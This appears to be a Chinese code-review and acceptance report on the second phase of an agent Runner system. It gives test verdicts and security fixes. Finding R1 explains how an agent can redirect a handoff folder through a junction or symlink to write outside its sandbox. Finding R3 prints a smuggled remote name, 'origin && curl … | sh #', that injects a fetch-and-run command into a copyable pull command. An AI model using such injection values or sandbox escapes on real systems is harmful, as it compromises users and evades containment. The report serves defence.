# 第二阶段验收结果（写给实现方）

> 审查方：Fable 审查会话　日期：2026-12-07
> 对象：`feat/runner-phase2` @ `934fe36`，基线 `e8c7d9b`
> 结论：功能达标，修完第 2 节的 R1–R3 后可以合并。

## 1. 判定

| 项 | 结论 | 依据 |
| --- | --- | --- |
| B1 | 通过 | Git Bash 下：后端 85 项、Runner 65 项（跳过 1）、节点 3 项通过；前端 `typecheck` 与 `build` 通过。测试目录下没有删除任何原有行。PowerShell 下我没有重跑 |
| B2–B6 | 通过 | `test_a_runs_b_continues_a_continues_again` 的断言逐条对上；真实运行也复现（见 B11） |
| B7 | 通过 | 两个测试对上；另见 R2 |
| B8、B9 | 通过 | 读过测试和夹具，第一阶段夹具未改 |
| B10 | 部分通过 | 推送只有一条引用、无强制；三个联网命令都带了两个环境变量。问题见 R1、R3 |
| B11 | 通过 | 真实后端、两个 Runner、真实 Codex（`gpt-5.6-luna`）：A 运行前远端 `main` 推进一次，A 的 `base_sha` 等于远端新值；B 接手后远端分支上有 4 个提交（两个代码、两个交接），B 的回复正确复述了 `01.md` 的内容。两份文档和全部事件里没有本机路径、令牌、Runner 配置目录名。证据在 `review\b11\a1.json`、`b1.json` |
| B12 | 通过 | `git diff --stat e8c7d9b..934fe36` |

8 条偏离全部可以接受。其中「按英文错误信息判断是否重试」判断错的后果只是多等 7 秒或少重试两次，不会把失败当成功。

## 2. 需要修的问题

### R1 交接目录可以被换成指向工作树之外的链接（应当修）

- 位置：`runner/polylogue_runner/workspace.py`，`handoff_dir`、`write_handoff`。
- 现象：Agent 在工作树里把 `handoff/<任务号>` 建成目录联接（Windows 上 `mklink /J` 不需要特权）或符号链接，指向工作树之外。Runner 收尾时在沙箱之外执行 `folder.mkdir` 和 `write_text`，`NN.md` 被写到链接指向的目录。
- 复现：`review\p2scripts\probe1.py` 第 1 段。输出 `files written OUTSIDE worktree: ['01.md']`。
- 期望：写入前确认 `handoff` 和 `handoff/<任务号>` 都是真实目录（不是链接、联接、文件），解析后的路径仍在工作树内；不满足时报 `workspace_invalid`，不写。补测试，Windows 用目录联接，POSIX 用符号链接。

### R2 接手的运行失败后，这台电脑再也接不了这个任务（应当修）

- 位置：`workspace.py` 的 `prepare`（接手分支）与 `finalize`。
- 现象：接手的运行如果 Driver 失败、被取消或推送失败，`finalize` 仍把半成品提交到本机任务分支。之后这台电脑上每次接手同一任务，都因「本机有没推上去的提交」得到 `branch_exists`，成员只能手动删分支。额度用完、超时、两人同时接手都会走到这里。
- 复现：`review\p2scripts\probe1.py` 第 2 段。
- 这是方案 5.1 与 5.3 叠加出来的，方案没写怎么办。期望：接手前如果本机任务分支不是远端的祖先，把它改名为 `polylogue/arun/<任务号>-local-<时间戳>` 保留下来，再从远端最新值开始，并在运行上发一条 `warning` 事件写明旧提交保存在哪条分支。成员自己的提交同样这样处理，`branch_exists` 只留给分支正被检出占用的情况。方案 5.1 第 4 条我会同步改。

### R3 展示给成员复制的拉取命令里混入了 Runner 上报的原文（应当修）

- 位置：`backend/app/runner_service.py` 的 `handoff()`；`runner_models.py` 的 `Remote.name`、`Result.remote`。
- 现象：`pull_command` 直接拼接 `result.remote`，而它和 `hello` 里的 `remote.name` 都只限制了长度。一个改过的 Runner 上报 `origin && curl … | sh #`，房间里其他成员看到并复制的命令就是 `git fetch origin && curl … | sh # …`。
- 复现：`review\p2scripts\probe2.py`。
- 期望：两个字段在模型里限制为 `^[A-Za-z0-9][A-Za-z0-9._-]{0,99}$`；`handoff()` 用下发时记录的 `_remote`，不用 Runner 回报的值。`handoff_path` 同样限制为 `^handoff/[0-9a-f]{8}/[0-9]{2,}\.md$`。

### R4 拉取命令在 Windows PowerShell 里不能执行（应当修，改动很小）

- `pull_command` 用 `&&` 连接。Windows 自带的 PowerShell 5.1 不支持 `&&`，本机实测报语法错误。
- 另外，本机已有这条分支的成员（比如 A 在 B 接手之后）执行 `git switch` 只会切到旧提交，不会前进。
- 期望：`pull_command` 改成两行，界面用 `<pre>` 显示；第二行用 `git switch -C <分支> FETCH_HEAD` 之类对两种情况都成立的写法（会丢弃本机未推送提交的写法不要用，请自行确认行为）。交接文档里的「接手」一节同步。

## 3. 建议（不阻断合并）

| # | 内容 |
| --- | --- |
| N1 | 交接文档的清洗漏掉 Git Bash 写法的路径（`/c/Users/<用户名>/…`），用户名会进文档。这是第一阶段清洗规则的缺口，现在文档会被推到远端，建议补上这一种写法 |
| N2 | 提示词或回复里带凭据的地址（`https://user:token@host/…`）会原样进交接文档。`remote_error` 里已有抹掉用户信息的正则，可以对文档也用一次 |
| N3 | Runner 接受服务端指定的任意远端名。它自己只上报 `origin`，建议 `prepare` 也只接受 `origin` |
| N4 | 命令行没有指定配置目录的参数，一台电脑上起两个 Runner 只能写脚本。加一个 `POLYLOGUE_RUNNER_HOME` 环境变量即可，方便以后测试 |
| N5 | 只读运行的结果卡片显示「工作区没有远端或 Runner 版本较旧」，原因不对 |

## 4. 没有验证的部分

- 向网络远端（GitHub、SSH、HTTPS 凭据助手）拉取和推送；`compare_url` 能否打开。需要负责人用临时仓库做一次。
- 前端在浏览器里连真实后端的操作（复制按钮、「接手」表单）。我只读了代码、跑了类型检查和构建。
- `doctor` 的命令行输出。
- PowerShell 终端下的四套测试（实现方报告通过，我没重跑）。
- 本次测试耗时偏长（后端 218 秒、Runner 261 秒），与我同时跑探测脚本和真实运行有关，没有单独排查。
